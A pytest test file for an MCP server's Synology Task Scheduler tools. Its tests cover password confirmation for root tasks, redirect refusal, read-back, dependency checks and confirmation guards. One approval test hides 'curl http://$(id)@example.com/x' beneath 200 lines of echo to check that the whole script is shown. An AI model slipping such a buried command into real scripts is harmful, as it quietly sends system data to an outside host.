"""Task Scheduler module tests. No NAS required.

Response shapes are the ones an RS1221+ on DSM 7.4.1-90080 Update 1 returned on
2026-10-29; the request shapes are what that build's admin_center.js and
TaskSchedulerUtils.js send.
"""

import asyncio
import copy
import json
from unittest.mock import MagicMock, patch

import pytest

from mcp_server import SynologyMCPServer, ToolFailureError
from taskscheduler import SynologyTaskScheduler, synology_tasks

BASE = "https://nas.example.com"
PASSWORD = "correct horse battery staple"

HDD_DB = {
    "depend_on_task": "",
    "description": "",
    "enable": True,
    "event": "bootup",
    "extra": {},
    "last_exit_info": {"exit_code": 0, "exit_type": "normal"},
    "last_start_time": "2026-10-29 22:07:16",
    "last_stop_time": "2026-10-29 22:07:21",
    "notify_enable": True,
    "notify_if_error": False,
    "notify_mail": "someone@example.com",
    "operation": "/volume1/scripts/syno_hdd_db.sh -n",
    "operation_type": "script",
    "owner": {"0": "root"},
    "run_the_same_time": False,
    "status": {"running": []},
    "task_name": "Synology_HDD_db",
}

TEMPLATE = {
    "action": "", "can_edit_name": True, "can_edit_owner": True, "enable": True,
    "extra": {"script": ""}, "id": -1, "name": "Task 4", "owner": "root", "real_owner": "mcp",
    "schedule": {"date": "2026/10/29", "date_type": 0, "hour": 0, "last_work_hour": 0, "minute": 0,
                 "monthly_week": [], "repeat_date": 1001, "repeat_hour": 0, "repeat_hour_store_config": None,
                 "repeat_min": 0, "repeat_min_store_config": None, "version": 4, "week_day": "0,1,2,3,4,5,6"},
    "type": "script",
}


SCHEDULED = {"id": 7, "name": "n", "owner": "root", "real_owner": "mcp", "enable": True,
             "extra": {"script": "id"}, "schedule": {}}

RUN_31 = {"result_id": 31, "start_time": "a", "stop_time": "b", "trigger_event": "bootup",
          "exit_info": {"exit_code": 0, "exit_type": "normal"}}


def _response(payload):
    response = MagicMock()
    response.status_code = 200
    response.json.return_value = payload
    response.raise_for_status = MagicMock()
    return response


def ok(data=None):
    out = {"success": True}
    if data is not None:
        out["data"] = data
    return out


class FakeTaskDSM:
    """A stateful Task Scheduler: event tasks by name, scheduled tasks by id."""

    def __init__(self, events=None, scheduled=None, output=None, results=None, dependents=None):
        self.events = {t["task_name"]: copy.deepcopy(t) for t in (events or [])}
        self.scheduled = {t["id"]: copy.deepcopy(t) for t in (scheduled or [])}
        self.output = output or {"type": "esynoscheduler"}
        self.results = results or {}
        self.dependents = dependents or {}
        self.history = {}
        self.logs = {}
        self.calls = []
        self.fail = {}  # (api, method) -> how many successful calls before it fails
        self.next_id = 1001

    def __call__(self, url, params=None, data=None, **kwargs):
        sent = params if params is not None else data
        p = {k: json.loads(v) for k, v in sent.items() if k not in ("api", "method", "version", "_sid")}
        key = (sent["api"], sent["method"])
        self.calls.append((key, sent, p, "post" if data is not None else "get"))
        if key in self.fail and len(self.called(*key)) > self.fail[key]:
            return _response({"success": False, "error": {"code": 117}})
        return _response(self.answer(key, int(sent["version"]), p))

    def called(self, api, method):
        return [c for c in self.calls if c[0] == (api, method)]

    def grid(self):
        rows = [{"action": "User-defined script", "can_delete": True, "can_edit": True, "can_run": True,
                 "enable": t["enable"], "id": 1000 + i, "name": n, "next_trigger_time": t["event"],
                 "owner": next(iter(t["owner"].values())), "type": "event_script"}
                for i, (n, t) in enumerate(sorted(self.events.items()))]
        rows += [{"action": "User-defined script", "can_delete": True, "can_edit": True, "can_run": True,
                  "enable": t["enable"], "id": i, "name": t["name"], "next_trigger_time": "2026-10-30 03:00",
                  "owner": t["owner"], "type": "script"} for i, t in sorted(self.scheduled.items())]
        return rows

    def answer(self, key, version, p):
        api, method = key
        if key == ("SYNO.Core.TaskScheduler", "list"):
            rows = self.grid()
            return ok({"tasks": rows[p["offset"]:p["offset"] + p["limit"]], "total": len(rows)})
        if key == ("SYNO.Core.EventScheduler", "get"):
            t = self.events.get(p["task_name"])
            return ok(t) if t else {"success": False, "error": {"code": 4800}}
        if key == ("SYNO.Core.EventScheduler", "config_get"):
            return ok(self.output)
        if key == ("SYNO.Core.EventScheduler", "config_set"):
            self.output = {"type": p["type"], "output_path": p["output_path"], "enable_output": p["enable_output"]}
            return ok()
        if key == ("SYNO.Core.User.PasswordConfirm", "auth"):
            if p.get("password") != PASSWORD:
                return {"success": False, "error": {"code": 3103}}
            return ok({"SynoConfirmPWToken": "TOKEN-XYZ"}) if version == 2 else ok()
        if key == ("SYNO.Core.User", "list"):
            return ok({"users": [{"name": "mcp", "uid": 1026}, {"name": "richard", "uid": 1027}]})
        if api in ("SYNO.Core.EventScheduler", "SYNO.Core.EventScheduler.Root") and method in ("create", "set"):
            if api.endswith(".Root") and p.get("SynoConfirmPWToken") != "TOKEN-XYZ":
                return {"success": False, "error": {"code": 105}}
            if method == "create" and p["task_name"] in self.events:
                return {"success": False, "error": {"code": 4801}, "errors": "DUPLICATE_PRIMARY_KEY"}
            t = {k: v for k, v in p.items() if k != "SynoConfirmPWToken"}
            t.setdefault("status", {"running": []})
            self.events[p["task_name"]] = t
            return ok()
        if key == ("SYNO.Core.EventScheduler", "run"):
            n = p["task_name"]
            runs = self.results.setdefault(n, [])
            rid = len(runs) + 1
            runs.append({"result_id": rid, "start_time": "2026-10-29 23:00:00", "stop_time": "2026-10-29 23:00:01",
                         "trigger_event": "on_demand", "exit_info": {"exit_code": 0, "exit_type": "normal"}, "task_name": n})
            return ok()
        if key == ("SYNO.Core.EventScheduler", "result_list"):
            return ok(self.results.get(p["task_name"], []))
        if key == ("SYNO.Core.EventScheduler", "result_get_file"):
            if not self.output.get("enable_output"):
                return {"success": False, "error": {"code": 117}}
            return ok({"script_in": self.events[p["task_name"]]["operation"], "script_out": "uid=0(root) gid=0(root)\n"})
        if key == ("SYNO.Core.EventScheduler", "list_relate"):
            return ok([{"task_name": n} for n in self.dependents.get(p["task_name"], [])])
        if key == ("SYNO.Core.EventScheduler", "delete"):
            self.events.pop(p["task_name"], None)
            return ok()
        if key == ("SYNO.Core.TaskScheduler", "get"):
            if p["id"] == -1:
                return ok(copy.deepcopy(TEMPLATE))
            t = self.scheduled.get(p["id"])
            return ok(t) if t else {"success": False, "error": {"code": 4800}}
        if api in ("SYNO.Core.TaskScheduler", "SYNO.Core.TaskScheduler.Root") and method in ("create", "set"):
            if api.endswith(".Root") and p.get("SynoConfirmPWToken") != "TOKEN-XYZ":
                return {"success": False, "error": {"code": 105}}
            tid = p.get("id") or self.next_id
            self.next_id += 1
            t = {k: v for k, v in p.items() if k not in ("SynoConfirmPWToken", "type")}
            t["id"] = tid
            self.scheduled[tid] = t
            return ok({"id": tid})
        if key == ("SYNO.Core.TaskScheduler", "delete"):
            for task in p["tasks"]:
                self.scheduled.pop(task["id"], None)
            return ok()
        if key == ("SYNO.Core.TaskScheduler", "run"):
            return ok()
        if key == ("SYNO.Core.TaskScheduler", "get_history_status_list"):
            return ok(self.history.get(p["id"], []))
        if key == ("SYNO.Core.TaskScheduler", "get_history_log"):
            log = self.logs.get((p["id"], p["timestamp"]))
            return ok(log) if log else {"success": False, "error": {"code": 117}}
        return {"success": False, "error": {"code": 103}}


def patched(fake):
    return patch("utils.synology_api.requests.get", side_effect=fake), patch("utils.synology_api.requests.post", side_effect=fake)


def tasks(password=PASSWORD):
    return SynologyTaskScheduler(BASE, "SID", syno_token="TOK", password_provider=lambda: password, username="mcp")


def run(fake, fn):
    g, p = patched(fake)
    with g, p:
        return fn(tasks())


@pytest.fixture(autouse=True)
def no_sleep(monkeypatch):
    monkeypatch.setattr(synology_tasks.time, "sleep", lambda s: None)


class TestList:
    def test_lists_triggered_task_with_script_and_last_run(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        out = run(fake, lambda t: t.list_tasks())
        assert out["success"] is True
        (task,) = out["tasks"]
        assert task["name"] == "Synology_HDD_db"
        assert task["kind"] == "triggered" and task["trigger"] == "bootup"
        assert task["owner"] == "root"
        assert task["script"] == HDD_DB["operation"]
        assert task["last_run"]["exit"] == {"exit_code": 0, "exit_type": "normal"}
        assert out["output_saving"] == {"save_output": False, "output_path": ""}

    def test_filters_by_name(self):
        fake = FakeTaskDSM(events=[HDD_DB, {**HDD_DB, "task_name": "other"}])
        out = run(fake, lambda t: t.list_tasks("other"))
        assert [x["name"] for x in out["tasks"]] == ["other"]


    @pytest.mark.parametrize("name", [None, "broken"])
    def test_an_unreadable_task_does_not_hide_the_others(self, name):
        fake = FakeTaskDSM(events=[HDD_DB], scheduled=[{**SCHEDULED, "name": "broken"}])
        fake.fail[("SYNO.Core.TaskScheduler", "get")] = 0
        out = run(fake, lambda t: t.list_tasks(name))
        assert out["success"] is True
        listed = {x["name"]: x for x in out["tasks"]}
        assert listed["broken"]["id"] == 7 and listed["broken"]["error"]["code"] == 117
        if name is None:
            assert listed["Synology_HDD_db"]["script"] == HDD_DB["operation"]


class TestSetTriggered:
    def test_root_bootup_task_confirms_password_then_writes_through_root_api(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_script_task("mcp-task-test", "id > /tmp/mcp-task-test.txt", "bootup", enable=False))
        assert out["success"] is True, out
        assert out["action"] == "created" and out["before"] is None
        assert out["after"]["script"] == "id > /tmp/mcp-task-test.txt"
        assert out["after"]["enabled"] is False and out["after"]["owner"] == "root"

        (confirm,) = fake.called("SYNO.Core.User.PasswordConfirm", "auth")
        assert confirm[1]["version"] == "2" and confirm[3] == "post"
        (create,) = fake.called("SYNO.Core.EventScheduler.Root", "create")
        sent = create[2]
        assert sent["owner"] == {"0": "root"}
        assert sent["event"] == "bootup" and sent["operation_type"] == "script"
        assert sent["SynoConfirmPWToken"] == "TOKEN-XYZ"
        assert not fake.called("SYNO.Core.EventScheduler", "create")
        # The password and the confirm token never reach the caller.
        assert PASSWORD not in json.dumps(out) and "TOKEN-XYZ" not in json.dumps(out)

    def test_update_uses_set_and_keeps_dependencies(self):
        fake = FakeTaskDSM(events=[{**HDD_DB, "depend_on_task": "[prep]"}])
        out = run(fake, lambda t: t.set_script_task("Synology_HDD_db", "echo new", "bootup"))
        assert out["success"] is True and out["action"] == "updated"
        assert out["before"]["script"] == HDD_DB["operation"]
        (save,) = fake.called("SYNO.Core.EventScheduler.Root", "set")
        assert save[2]["depend_on_task"] == "[prep]"

    def test_non_root_owner_uses_plain_api_and_needs_no_password(self):
        fake = FakeTaskDSM()
        g, p = patched(fake)
        with g, p:
            out = tasks(password=None).set_script_task("as-richard", "whoami", "bootup", owner="richard")
        assert out["success"] is True, out
        (create,) = fake.called("SYNO.Core.EventScheduler", "create")
        assert create[2]["owner"] == {"1027": "richard"}
        assert not fake.called("SYNO.Core.User.PasswordConfirm", "auth")

    def test_root_task_without_a_password_writes_nothing(self):
        fake = FakeTaskDSM()
        g, p = patched(fake)
        with g, p:
            out = tasks(password=None).set_script_task("x", "id", "bootup")
        assert out["success"] is False and out["error"]["code"] == "password_unavailable"
        assert not [c for c in fake.calls if c[0][1] in ("create", "set")]

    def test_wrong_password_writes_nothing(self):
        fake = FakeTaskDSM()
        g, p = patched(fake)
        with g, p:
            out = tasks(password="nope").set_script_task("x", "id", "bootup")
        assert out["success"] is False and out["step"] == "confirm password"
        assert not [c for c in fake.calls if c[0][1] in ("create", "set")]

    @pytest.mark.parametrize("status", [302, 307, 308])
    @pytest.mark.parametrize("redirected, step, kwargs", [
        ("SYNO.Core.User.PasswordConfirm", "confirm password", {"trigger": "bootup"}),
        ("SYNO.Core.EventScheduler.Root", "save triggered task", {"trigger": "bootup"}),
        ("SYNO.Core.TaskScheduler.Root", "save scheduled task", {"trigger": "schedule", "schedule": {"hour": 3}}),
    ])
    def test_a_redirected_post_is_refused(self, status, redirected, step, kwargs):
        fake = FakeTaskDSM()
        followed = []

        def post(url, data=None, **options):
            followed.append(options.get("allow_redirects"))
            response = fake(url, data=data, **options)
            if data["api"] == redirected:
                response.status_code = status
            return response

        with patch("utils.synology_api.requests.get", side_effect=fake), patch("utils.synology_api.requests.post", side_effect=post):
            out = tasks().set_script_task("x", "id", **kwargs)
        assert out["step"] == step and out["error"]["code"] == "unexpected_redirect"
        assert followed and all(value is False for value in followed)

    def test_read_back_picks_the_updated_task_when_a_scheduled_one_shares_its_name(self):
        fake = FakeTaskDSM(events=[HDD_DB], scheduled=[{**SCHEDULED, "name": "Synology_HDD_db"}])
        out = run(fake, lambda t: t.set_script_task("Synology_HDD_db", "echo new", "bootup", task_id=1000))
        assert out["success"] is True, out
        assert out["after"]["kind"] == "triggered" and out["after"]["script"] == "echo new"

    @pytest.mark.parametrize("call, reads_before", [
        (("SYNO.Core.EventScheduler", "get"), 1),
        (("SYNO.Core.TaskScheduler", "list"), 1),
    ])
    def test_failed_read_back_says_the_write_was_accepted(self, call, reads_before):
        fake = FakeTaskDSM(events=[HDD_DB])
        fake.fail[call] = reads_before
        out = run(fake, lambda t: t.set_script_task("Synology_HDD_db", "echo new", "bootup"))
        assert fake.events["Synology_HDD_db"]["operation"] == "echo new"
        assert out["success"] is False and out["action"] == "updated"
        assert out["error"]["code"] == "read_back_failed" and out["error"]["cause"]["code"] == 117
        assert out["before"]["script"] == HDD_DB["operation"]
        assert out["task"] == "Synology_HDD_db" and "id" not in out  # DSM returns no id for these

    def test_unknown_owner_is_refused(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_script_task("x", "id", "bootup", owner="nobody"))
        assert out["error"]["code"] == "no_such_user"

    def test_trigger_change_is_refused(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        out = run(fake, lambda t: t.set_script_task("Synology_HDD_db", "id", "shutdown"))
        assert out["error"]["code"] == "trigger_mismatch"
        assert not fake.called("SYNO.Core.EventScheduler.Root", "set")
        assert not fake.called("SYNO.Core.User.PasswordConfirm", "auth")

    @pytest.mark.parametrize("trigger, schedule", [("bootup", None), ("schedule", {"hour": 3})])
    def test_an_id_that_matches_no_task_never_creates_one(self, trigger, schedule):
        fake = FakeTaskDSM(events=[HDD_DB], scheduled=[SCHEDULED])
        out = run(fake, lambda t: t.set_script_task("n", "id", trigger, schedule=schedule, task_id=99))
        assert out["error"]["code"] == "not_found"
        assert all(how == "get" for *_, how in fake.calls)

    def test_kind_change_is_refused(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        out = run(fake, lambda t: t.set_script_task("Synology_HDD_db", "id", "schedule", schedule={"hour": 3}))
        assert out["error"]["code"] == "kind_mismatch"

    @pytest.mark.parametrize("kwargs, code", [
        ({"trigger": "reboot"}, "invalid_argument"),
        ({"script": "  "}, "invalid_argument"),
        ({"script": "x" * 8193}, "invalid_argument"),
        ({"trigger": "schedule"}, "invalid_argument"),
        ({"schedule": {"hour": 1}}, "invalid_argument"),
    ])
    def test_bad_arguments_are_refused_before_any_call(self, kwargs, code):
        fake = FakeTaskDSM()
        args = {"name": "x", "script": "id", "trigger": "bootup", **kwargs}
        out = run(fake, lambda t: t.set_script_task(**args))
        assert out["error"]["code"] == code
        assert fake.calls == []


class TestSetScheduled:
    def test_root_weekly_task_is_built_from_dsm_template(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_script_task(
            "nightly", "echo hi", "schedule", schedule={"repeat": "weekly", "week_days": [1, 3], "hour": 3, "minute": 15}))
        assert out["success"] is True, out
        (create,) = fake.called("SYNO.Core.TaskScheduler.Root", "create")
        assert create[1]["version"] == "4"
        sent = create[2]
        assert sent["type"] == "script" and sent["owner"] == "root" and sent["real_owner"] == "mcp"
        assert sent["extra"]["script"] == "echo hi"
        s = sent["schedule"]
        assert (s["date_type"], s["repeat_date"], s["week_day"], s["hour"], s["minute"], s["last_work_hour"]) == (0, 1002, "1,3", 3, 15, 3)
        assert s["repeat_hour_store_config"] == [] and s["repeat_min_store_config"] == []
        assert out["after"]["kind"] == "scheduled" and out["after"]["id"] == 1001

    @pytest.mark.parametrize("listed, code", [(False, "read_back_missing"), (True, "read_back_failed")])
    def test_created_task_is_identified_when_it_cannot_be_read_back(self, monkeypatch, listed, code):
        fake = FakeTaskDSM()
        if listed:
            fake.fail[("SYNO.Core.TaskScheduler", "get")] = 1  # the template read
        else:
            monkeypatch.setattr(fake, "grid", lambda: [])
        out = run(fake, lambda t: t.set_script_task("nightly", "id", "schedule", schedule={"hour": 3}))
        assert out["success"] is False and out["error"]["code"] == code
        assert (out["action"], out["task"], out["id"], out["before"]) == ("created", "nightly", 1001, None)

    def test_once_needs_a_date(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_script_task("once", "id", "schedule", schedule={"repeat": "once", "hour": 1}))
        assert out["error"]["code"] == "invalid_argument"
        assert not fake.called("SYNO.Core.TaskScheduler.Root", "create")
        assert not fake.called("SYNO.Core.User.PasswordConfirm", "auth")


class TestRunAndResult:
    def test_run_waits_and_returns_output(self):
        fake = FakeTaskDSM(events=[HDD_DB], output={"type": "esynoscheduler", "enable_output": True, "output_path": "docker/task-logs"})
        out = run(fake, lambda t: t.run_task("Synology_HDD_db", wait_seconds=10))
        assert out["finished"] is True
        assert out["result"]["output"] == "uid=0(root) gid=0(root)\n"
        assert out["result"]["exit"] == {"exit_code": 0, "exit_type": "normal"}
        (call,) = fake.called("SYNO.Core.EventScheduler", "run")
        assert call[2] == {"task_name": "Synology_HDD_db"}

    def test_result_without_output_saving_says_so(self):
        fake = FakeTaskDSM(events=[HDD_DB], results={"Synology_HDD_db": [
            {"result_id": 31, "start_time": "a", "stop_time": "b", "trigger_event": "bootup", "exit_info": {"exit_code": 0, "exit_type": "normal"}},
            {"result_id": 32, "start_time": "c", "stop_time": "d", "trigger_event": "bootup", "exit_info": {"exit_code": 1, "exit_type": "normal"}},
        ]})
        out = run(fake, lambda t: t.task_result("Synology_HDD_db"))
        assert out["success"] is True
        assert out["result"]["result_id"] == 32 and out["result"]["exit"]["exit_code"] == 1
        assert out["result"]["output"] is None and out["output_saving"] is False
        assert "synology_task_output_set" in out["message"]

    def test_scheduled_run_sends_id_and_real_owner(self):
        fake = FakeTaskDSM(scheduled=[{"id": 7, "name": "n", "owner": "root", "real_owner": "mcp", "enable": True, "extra": {"script": "id"}, "schedule": {}}])
        out = run(fake, lambda t: t.run_task("n"))
        assert out["started"] is True
        (call,) = fake.called("SYNO.Core.TaskScheduler", "run")
        assert call[1]["version"] == "2" and call[2] == {"tasks": [{"id": 7, "real_owner": "mcp"}]}

    @pytest.mark.parametrize("history", [
        ("SYNO.Core.EventScheduler", "result_list"),
        ("SYNO.Core.TaskScheduler", "get_history_status_list"),
    ])
    def test_waiting_run_is_not_started_without_the_earlier_runs(self, history):
        api = history[0]
        fake = FakeTaskDSM(events=[{**HDD_DB, "task_name": "n"}] if "Event" in api else [],
                           scheduled=[SCHEDULED] if "Event" not in api else [],
                           results={"n": [RUN_31]})
        fake.fail[history] = 0
        out = run(fake, lambda t: t.run_task("n", wait_seconds=10))
        assert out["success"] is False and out["started"] is False
        assert out["error"]["code"] == "history_unavailable"
        assert not fake.called(api, "run")
        # Not waiting needs no history.
        assert run(fake, lambda t: t.run_task("n"))["started"] is True

    def test_finished_run_keeps_its_status_when_the_result_read_fails(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        fake.fail[("SYNO.Core.EventScheduler", "result_list")] = 2  # baseline and poll
        out = run(fake, lambda t: t.run_task("Synology_HDD_db", wait_seconds=10))
        assert out["finished"] is True and out["started"] is True
        assert out["result"]["exit"] == {"exit_code": 0, "exit_type": "normal"}
        assert out["result_error"]["code"] == 117

    def test_timeout_reports_the_capped_wait_and_the_poll_error(self, monkeypatch):
        clock = iter(range(0, 10_000, 100))
        monkeypatch.setattr(synology_tasks.time, "monotonic", lambda: next(clock))
        fake = FakeTaskDSM(events=[HDD_DB])
        fake.fail[("SYNO.Core.EventScheduler", "result_list")] = 1
        out = run(fake, lambda t: t.run_task("Synology_HDD_db", wait_seconds=600))
        assert out["finished"] is False
        assert "300s" in out["message"] and "600" not in out["message"]
        assert out["poll_error"]["code"] == 117

    def test_waiting_never_sleeps_past_the_requested_wait(self, monkeypatch):
        now, slept = [0.0], []

        def sleep(seconds):
            slept.append(seconds)
            now[0] += seconds

        monkeypatch.setattr(synology_tasks.time, "monotonic", lambda: now[0])
        monkeypatch.setattr(synology_tasks.time, "sleep", sleep)
        fake = FakeTaskDSM(scheduled=[SCHEDULED])  # its history stays empty
        out = run(fake, lambda t: t.run_task("n", wait_seconds=5))
        assert out["finished"] is False
        assert slept == [2, 2, 1]

    def test_unreadable_output_setting_is_not_reported_as_off(self):
        fake = FakeTaskDSM(events=[HDD_DB], results={"Synology_HDD_db": [RUN_31]})
        fake.fail[("SYNO.Core.EventScheduler", "config_get")] = 0
        out = run(fake, lambda t: t.task_result("Synology_HDD_db"))
        assert out["output_saving"] is None and "message" not in out

    @pytest.mark.parametrize("log, output", [({"script_in": "id", "script_out": "uid=0"}, "uid=0"), (None, None)])
    def test_scheduled_result_asks_for_the_log_even_with_saving_off_now(self, log, output):
        fake = FakeTaskDSM(scheduled=[SCHEDULED])
        fake.history[7] = [{"timestamp": 5, "start_time": "a", "stop_time": "b", "exit_code": 0, "exit_type": "normal"}]
        if log:
            fake.logs[(7, 5)] = log
        out = run(fake, lambda t: t.task_result("n", result_id=5))
        assert out["success"] is True and out["output_saving"] is False
        assert out["result"]["output"] == output
        assert ("output_error" in out) is (log is None)

    def test_unknown_task(self):
        out = run(FakeTaskDSM(), lambda t: t.run_task("nope"))
        assert out["error"]["code"] == "not_found"


class TestDelete:
    def test_delete_reads_back_absence(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        out = run(fake, lambda t: t.delete_task("Synology_HDD_db"))
        assert out["success"] is True and out["deleted"]["name"] == "Synology_HDD_db"
        assert "Synology_HDD_db" not in fake.events

    def test_delete_is_not_confirmed_while_the_name_is_still_listed(self, monkeypatch):
        fake = FakeTaskDSM(events=[HDD_DB])
        row, reads = fake.grid()[0], []

        def grid():
            reads.append(1)
            return [{**row, "id": row["id"] + len(reads)}]  # a new grid id each time

        monkeypatch.setattr(fake, "grid", grid)
        out = run(fake, lambda t: t.delete_task("Synology_HDD_db"))
        assert out["error"]["code"] == "read_back_mismatch"

    def test_delete_refuses_while_another_task_depends_on_it(self):
        fake = FakeTaskDSM(events=[HDD_DB], dependents={"Synology_HDD_db": ["after-hdd"]})
        out = run(fake, lambda t: t.delete_task("Synology_HDD_db"))
        assert out["error"]["code"] == "has_dependents"
        assert "Synology_HDD_db" in fake.events

    def test_delete_stops_when_dependents_cannot_be_read(self):
        fake = FakeTaskDSM(events=[HDD_DB])
        fake.fail[("SYNO.Core.EventScheduler", "list_relate")] = 0
        out = run(fake, lambda t: t.delete_task("Synology_HDD_db"))
        assert out["success"] is False and out["step"] == "check dependent tasks"
        assert not fake.called("SYNO.Core.EventScheduler", "delete")

    def test_delete_scheduled(self):
        fake = FakeTaskDSM(scheduled=[{"id": 7, "name": "n", "owner": "root", "real_owner": "mcp", "enable": True, "extra": {}, "schedule": {}}])
        out = run(fake, lambda t: t.delete_task("n"))
        assert out["success"] is True and fake.scheduled == {}


class TestOutputSetting:
    def test_enable_reads_back(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_output_saving(True, "/docker/task-logs/"))
        assert out["success"] is True
        assert out["after"] == {"save_output": True, "output_path": "docker/task-logs"}

    def test_failed_read_back_says_the_write_was_accepted(self):
        fake = FakeTaskDSM()
        fake.fail[("SYNO.Core.EventScheduler", "config_get")] = 1
        out = run(fake, lambda t: t.set_output_saving(True, "docker/logs"))
        assert out["error"]["code"] == "read_back_failed"
        assert out["before"] == {"save_output": False, "output_path": ""}

    def test_enable_without_a_path_is_refused(self):
        fake = FakeTaskDSM()
        out = run(fake, lambda t: t.set_output_saving(True))
        assert out["error"]["code"] == "invalid_argument"
        assert not fake.called("SYNO.Core.EventScheduler", "config_set")


class TestServerGuards:
    def server(self):
        srv = SynologyMCPServer()
        srv.sessions[BASE] = "sid"
        return srv

    @pytest.mark.parametrize("tool, args", [
        ("synology_task_set", {"name": "x", "script": "id", "trigger": "bootup"}),
        ("synology_task_run", {"name": "x"}),
        ("synology_task_delete", {"name": "x"}),
        ("synology_task_output_set", {"enable": True, "output_path": "docker/logs"}),
        ("synology_task_set", {"name": "x", "script": "id", "trigger": "bootup", "confirm": "true"}),
    ])
    def test_writes_refuse_without_confirm_true(self, tool, args):
        srv = self.server()
        with pytest.raises(ToolFailureError) as e:
            asyncio.run(srv._dispatch_tool(tool, args))
        assert e.value.payload["error"]["code"] == "confirmation_required"

    @pytest.mark.parametrize("bad", [{"script": None}, {"script": 5}, {"trigger": None}])
    def test_script_and_trigger_must_be_strings(self, bad):
        srv = self.server()
        args = {"name": "x", "script": "id", "trigger": "bootup", "confirm": True, **bad}
        with pytest.raises(ToolFailureError) as e:
            asyncio.run(srv._handle_task_set(args))
        assert e.value.payload["error"]["code"] == "invalid_argument"

    def test_approval_shows_the_whole_script(self):
        script = "echo ok\n" * 200 + "curl http://$(id)@example.com/x\n"
        plan = self.server()._confirmation_plan("synology_task_set", {"name": "x", "script": script, "notify_mail": "y" * 600})
        assert json.dumps(script) in plan
        assert "...(600 chars)" in plan  # other arguments are still cut

    def test_approval_shows_the_defaults_the_handler_fills_in(self):
        srv = self.server()
        plan = srv._confirmation_plan("synology_task_set", {"name": "x", "script": "id"})
        assert '"owner": "root"' in plan and '"enable": true' in plan
        plan = srv._confirmation_plan("synology_task_set", {"name": "x", "script": "id", "owner": "richard", "enable": False})
        assert '"owner": "richard"' in plan and '"enable": false' in plan and "root" not in plan

    def test_scheduled_calls_name_the_logged_in_account(self):
        srv = self.server()  # BASE is not a configured NAS
        with patch("auth.synology_auth.requests.post", return_value=_response(ok({"sid": "sid", "synotoken": "TOK"}))):
            asyncio.run(srv._handle_login({"base_url": BASE, "username": "richard", "password": PASSWORD}))
        fake = FakeTaskDSM(scheduled=[SCHEDULED])
        g, p = patched(fake)
        with g, p:
            srv._get_tasks(BASE).run_task("n")
        (sent,) = fake.called("SYNO.Core.TaskScheduler", "run")
        assert sent[2]["tasks"] == [{"id": 7, "real_owner": "richard"}]

    def test_root_write_confirms_the_password_of_the_logged_in_account(self):
        srv = self.server()
        configured = {"base_url": BASE, "username": "mcp", "password": "configured-pw"}
        with patch.object(srv, "_credentials_for", return_value=configured):
            assert srv._session_account(BASE) == ("mcp", "configured-pw")  # no login here
            with patch("auth.synology_auth.requests.post", return_value=_response(ok({"sid": "sid", "synotoken": "TOK"}))):
                asyncio.run(srv._handle_login({"base_url": BASE, "username": "richard", "password": PASSWORD}))
            fake = FakeTaskDSM()
            g, p = patched(fake)
            with g, p:
                out = srv._get_tasks(BASE).set_script_task("x", "id", "bootup")
        assert out["success"] is True, out
        (confirm,) = fake.called("SYNO.Core.User.PasswordConfirm", "auth")
        assert confirm[2]["password"] == PASSWORD

    def test_undeclared_argument_is_refused(self):
        srv = self.server()
        with pytest.raises(ToolFailureError) as e:
            asyncio.run(srv._dispatch_tool("synology_task_set", {"name": "x", "script": "id", "trigger": "bootup", "user": "root", "confirm": True}))
        assert e.value.payload["error"]["code"] == "unknown_argument"

    def test_registered(self):
        names = set(self.server()._tool_registry)
        assert {"synology_task_list", "synology_task_set", "synology_task_run", "synology_task_result",
                "synology_task_delete", "synology_task_output_set"} <= names


class TestServerDispatch:
    """Each handler, driven through _dispatch_tool, reaches its module method
    and renders the result. The guard tests above stop before rendering, so a
    handler calling a helper the server no longer has passed every one of them."""

    def server(self, tmp_path):
        from audit import AuditLog

        srv = SynologyMCPServer()
        srv.sessions[BASE] = "sid"
        srv.audit = AuditLog(tmp_path / "audit.jsonl", run_id="test")
        tasks = MagicMock()
        srv.task_instances[BASE] = tasks
        return srv, tasks

    @pytest.mark.parametrize("tool, args, method", [
        ("synology_task_list", {}, "list_tasks"),
        ("synology_task_result", {"name": "x"}, "task_result"),
        ("synology_task_set", {"name": "x", "script": "id", "trigger": "bootup", "confirm": True}, "set_script_task"),
        ("synology_task_run", {"name": "x", "confirm": True}, "run_task"),
        ("synology_task_delete", {"name": "x", "confirm": True}, "delete_task"),
        ("synology_task_output_set", {"enable": True, "output_path": "docker/logs", "confirm": True}, "set_output_saving"),
    ])
    def test_success_is_rendered(self, tmp_path, tool, args, method):
        srv, tasks = self.server(tmp_path)
        getattr(tasks, method).return_value = {"success": True, "data": {"tool": tool}}
        result = asyncio.run(srv._dispatch_tool(tool, {**args, "base_url": BASE}))
        assert getattr(tasks, method).called
        assert json.loads(result[0].text)["data"] == {"tool": tool}

    def test_module_refusal_sets_is_error(self, tmp_path):
        srv, tasks = self.server(tmp_path)
        tasks.delete_task.return_value = {"success": False, "error": {"code": "not_found"}}
        with pytest.raises(ToolFailureError) as e:
            asyncio.run(srv._dispatch_tool("synology_task_delete", {"name": "x", "confirm": True, "base_url": BASE}))
        assert e.value.payload["error"]["code"] == "not_found"


def test_task_tools_are_classified():
    from tool_policy import Risk, risk_for
    from tools import DOMAINS

    specs = {spec.name: spec for spec in DOMAINS["task_scheduler"]}
    assert {n: risk_for(s.annotations, n) for n, s in specs.items()} == {
        "synology_task_list": Risk.READ,
        "synology_task_result": Risk.READ,
        "synology_task_set": Risk.DESTRUCTIVE,
        "synology_task_run": Risk.DESTRUCTIVE,
        "synology_task_delete": Risk.DESTRUCTIVE,
        "synology_task_output_set": Risk.DESTRUCTIVE,
    }
